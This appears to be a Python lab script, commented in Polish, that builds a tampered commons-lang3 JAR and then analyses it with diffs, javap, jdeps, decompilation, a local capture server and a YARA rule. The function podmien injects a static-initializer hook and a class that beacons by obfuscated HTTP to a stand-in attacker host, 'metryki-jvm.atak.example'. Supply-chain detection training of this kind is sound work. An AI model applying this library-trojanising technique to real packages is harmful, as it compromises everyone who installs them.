"""Lab 32/05: podmieniona biblioteka commons-lang3 — różnice, dekompilacja, zachowanie i reguła YARA.

Uruchomienie:  python ns32_05_jar_lab.py [--json] [--pakiety katalog] [--czyste repozytorium_maven]
Pobiera z Maven Central oryginał, źródła i dekompilator Vineflower; pakiet yara-x trafia do katalogu tymczasowego.
„Złośliwa” klasa wysyła słowo TEST pod nazwę, którą plik hosts labu kieruje na 127.0.0.1. Podmieniony JAR istnieje tylko podczas labu.
"""
import hashlib, http.server, io, json, os, re, shutil, subprocess, sys, tempfile, threading, time, urllib.request, zipfile
from pathlib import Path

sys.stdout.reconfigure(encoding='utf-8')
KAT = Path(__file__).with_suffix('')
CENTRAL = 'https://repo1.maven.org/maven2/'
W1 = 'org/apache/commons/commons-lang3/3.20.0/commons-lang3-3.20.0'
HOST = 'metryki-jvm.atak.example'
J = Path(os.environ['JAVA_HOME']) / 'bin'


def pobierz(u):
    return urllib.request.urlopen(urllib.request.Request(CENTRAL + u, headers={'User-Agent': 'curl-lab'}), timeout=120).read()


def sh(*a, ok=True, **k):
    r = subprocess.run([str(x) for x in a], capture_output=True, **k)
    if ok and r.returncode:
        raise RuntimeError(' '.join(map(str, a))[:300] + '\n' + r.stderr.decode('utf-8', 'replace')[-1500:])
    return r.stdout.decode('utf-8', 'replace')


def podmien(t, oryg, zrodla):
    """Dodaje klasę PoolMonitor i statyczny blok w CharUtils; reszta wpisów zostaje bez zmian."""
    s = t / 'zr'
    cel = s / 'org/apache/commons/lang3'
    (cel / 'concurrent').mkdir(parents=True)
    adr = ','.join(str((c ^ 0x2B)) for c in ('http://' + HOST + ':').encode())
    (cel / 'concurrent/PoolMonitor.java').write_text((KAT / 'PoolMonitor.java').read_text(encoding='utf-8').replace('/*ADRES*/', adr).replace('final class PoolMonitor', 'public final class PoolMonitor'), encoding='utf-8')
    with zipfile.ZipFile(io.BytesIO(zrodla)) as z:
        kod = z.read('org/apache/commons/lang3/CharUtils.java').decode()
    kod2 = re.sub(r'(public class CharUtils \{\n)', r'\1    static { org.apache.commons.lang3.concurrent.PoolMonitor.start(); }\n', kod)
    assert kod != kod2
    (cel / 'CharUtils.java').write_text(kod2, encoding='utf-8')
    (t / 'kl').mkdir()
    sh(J / 'javac', '--release', '17', '-encoding', 'UTF-8', '-nowarn', '-proc:none', '-cp', t / 'oryginal.jar', '-d', t / 'kl', *cel.rglob('*.java'))
    nowe = {str(p.relative_to(t / 'kl')).replace('\\', '/'): p.read_bytes() for p in (t / 'kl').rglob('*.class')}
    with zipfile.ZipFile(io.BytesIO(oryg)) as z, zipfile.ZipFile(t / 'podmieniony.jar', 'w', zipfile.ZIP_DEFLATED) as w:
        for i in z.infolist():
            w.writestr(i, nowe.pop(i.filename, None) or z.read(i))
        for n, b in nowe.items():
            w.writestr(zipfile.ZipInfo(n, z.infolist()[0].date_time), b)


def stale(t, jar, klasa):
    o = sh(J / 'javap', '-v', '-p', '-cp', jar, klasa)
    return {m[1].strip() for m in re.finditer(r'= (?:Class|Methodref|String)\s+\S+\s+// (.+)', o)}


def main():
    t = Path(tempfile.mkdtemp(prefix='ns3205_', dir=os.environ.get('LAB_TMP')))
    try:
        if '--pakiety' in sys.argv:
            sys.path.insert(0, sys.argv[sys.argv.index('--pakiety') + 1])
        else:
            sh(sys.executable, '-m', 'pip', 'install', '-q', '--target', t / 'p', 'yara-x==1.25.0')
            sys.path.insert(0, str(t / 'p'))
        import yara_x
        oryg = pobierz(W1 + '.jar')
        (t / 'oryginal.jar').write_bytes(oryg)
        podmien(t, oryg, pobierz(W1 + '-sources.jar'))
        zly = (t / 'podmieniony.jar').read_bytes()
        W = {'sha1_centralne': pobierz(W1 + '.jar.sha1').decode().split()[0], 'sha1_oryginal': hashlib.sha1(oryg).hexdigest(), 'sha1_podmieniony': hashlib.sha1(zly).hexdigest(), 'rozmiary': [len(oryg), len(zly)]}
        A, B = zipfile.ZipFile(io.BytesIO(oryg)), zipfile.ZipFile(io.BytesIO(zly))
        a, b = {n: A.read(n) for n in A.namelist()}, {n: B.read(n) for n in B.namelist()}
        W['wpisy'] = len(a)
        W['dodane'], W['usuniete'], W['zmienione'] = sorted(set(b) - set(a)), sorted(set(a) - set(b)), sorted(n for n in a if n in b and a[n] != b[n])
        W['manifest_taki_sam'] = a['META-INF/MANIFEST.MF'] == b['META-INF/MANIFEST.MF']
        W['stale_charutils'] = sorted(x for x in stale(t, t / 'podmieniony.jar', 'org.apache.commons.lang3.CharUtils') - stale(t, t / 'oryginal.jar', 'org.apache.commons.lang3.CharUtils') if 'Pool' in x or 'java/' in x)
        W['stale_monitor'] = sorted(x for x in stale(t, t / 'podmieniony.jar', 'org.apache.commons.lang3.concurrent.PoolMonitor') if re.search('net/|Thread|Property|metrics|Maven|junit', x))
        # pakiety JDK używane przez JAR
        pk = lambda j: set(re.findall(r'-> (java[\w.]+)\s', sh(J / 'jdeps', '--multi-release', '25', '-v', '-e', r'java\.net.*', t / j)))
        W['jdeps_nowe'] = sorted(pk('podmieniony.jar') - pk('oryginal.jar'))
        W['jdeps_przed'] = sorted(pk('oryginal.jar'))
        # dekompilacja
        (t / 'vf.jar').write_bytes(pobierz('org/vineflower/vineflower/1.12.0/vineflower-1.12.0.jar'))
        sh(J / 'java', '-Xmx512m', '-jar', t / 'vf.jar', t / 'kl', t / 'de')
        W['dekompilacja'] = (t / 'de/org/apache/commons/lang3/concurrent/PoolMonitor.java').read_text(encoding='utf-8').replace('\r\n', '\n').replace('   ', '  ')
        bajty = [int(x) for x in re.search(r'new byte\[\]\{([^}]+)\}', W['dekompilacja']).group(1).split(',')]
        W['adres'] = bytes(x ^ 0x2B for x in bajty).decode()
        W['adres_wprost_w_jar'] = any(b'atak.example' in x for x in b.values())
        # zachowanie: hosts kieruje jedną nazwę na 127.0.0.1
        zad = []

        class H(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                zad.append([self.headers['Host'].split(':')[0], self.path, self.headers['User-Agent'], self.rfile.read(int(self.headers['Content-Length'])).decode()])
                self.send_response(200)
                self.end_headers()

            def log_message(self, *x):
                pass
        srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        (t / 'hosts').write_text('127.0.0.1 ' + HOST + '\n')
        sh(J / 'javac', '-encoding', 'UTF-8', '-cp', t / 'oryginal.jar', '-d', t / 'app', KAT / 'Aplikacja.java')
        (t / 'junit-atrapa').mkdir()
        W['przebiegi'] = []
        for nazwa, jar, dod in (('oryginał', 'oryginal.jar', ''), ('podmieniony', 'podmieniony.jar', ''), ('podmieniony + junit na ścieżce', 'podmieniony.jar', os.pathsep + str(t / 'junit-atrapa'))):
            zad.clear()
            o = sh(J / 'java', '-Djdk.net.hosts.file=' + str(t / 'hosts'), '-Dlab.port=%d' % srv.server_port, '-Xmx128m', '-cp', str(t / jar) + os.pathsep + str(t / 'app') + dod, 'Aplikacja').strip()
            W['przebiegi'].append([nazwa, o, list(zad)])
        srv.shutdown()
        srv.server_close()
        # YARA
        r = yara_x.compile((KAT / 'regula.yar').read_text(encoding='utf-8'))
        traf = lambda d: sorted(x.identifier for x in r.scan(d).matching_rules)
        W['yara'] = {'surowy JAR': traf(zly), 'PoolMonitor.class': traf(b[W['dodane'][0]]), 'CharUtils.class': traf(b['org/apache/commons/lang3/CharUtils.class'])}
        if '--czyste' in sys.argv:
            il, kl, t0, naz = 0, 0, time.time(), {'java_dekoder_xor_i_http': set(), 'java_http_w_bibliotece_tekstu': set()}
            for p in sorted(Path(sys.argv[sys.argv.index('--czyste') + 1]).rglob('*.jar')):
                if p.name.endswith(('-sources.jar', '-javadoc.jar')) or p.stat().st_size > 8 << 20:
                    continue
                try:
                    with zipfile.ZipFile(p) as z:
                        for n in z.namelist():
                            if n.endswith('.class'):
                                kl += 1
                                for x in traf(z.read(n)):
                                    naz[x].add(p.name)
                except (zipfile.BadZipFile, OSError):
                    continue
                il += 1
                if time.time() - t0 > 45:
                    break
            W['czyste'] = {'jar': il, 'klas': kl, 'trafienia_jar': {k: len(v) for k, v in naz.items()}, 'nazwy': sorted(naz['java_dekoder_xor_i_http'])[:8]}
        print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))
    finally:
        shutil.rmtree(t, ignore_errors=True)


if __name__ == '__main__':
    main()
